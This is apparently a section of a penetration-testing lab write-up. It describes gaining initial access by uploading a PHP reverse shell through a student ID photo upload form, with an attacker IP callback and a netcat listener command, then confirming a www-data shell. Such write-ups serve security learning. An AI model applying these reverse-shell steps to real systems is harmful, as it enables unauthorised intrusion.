# 03 – Initial Access

## Objective

Obtain an initial shell on the target machine through the web application.

## 1. Identifying the Upload Functionality

During web enumeration, I discovered a student ID photo upload functionality.

I investigated the upload feature and used it to upload a PHP reverse shell.

## 2. Configuring PHP Reverse Shell

I used `php-reverse-shell.php` and modified its callback configuration.

| Setting | Value |
|---|---|
| Attacker IP | 192.168.244.150 |
| Listening Port | 1234 |

## 3. Starting Netcat Listener

On Kali Linux, I started a listener:

```bash
nc -lvnp 1234
```

## 4. Establishing the Reverse Shell

After uploading the modified PHP reverse shell through the student ID photo upload functionality, I triggered it through the website.

The target connected back to my Kali machine.

## 5. Confirming Initial Access

I checked the current user:

```bash
id
```

The output confirmed:

```text
uid=33(www-data) gid=33(www-data) groups=33(www-data)
```

This confirmed that I had successfully obtained a shell as `www-data`.

## 6. Navigating to /tmp

After obtaining the shell, I navigated to the temporary directory:

```bash
cd /tmp
```

I used this directory to prepare for transferring Linux privilege escalation enumeration tools.

## Outcome

Successfully obtained initial access to the target machine as `www-data` through the student ID photo upload functionality.

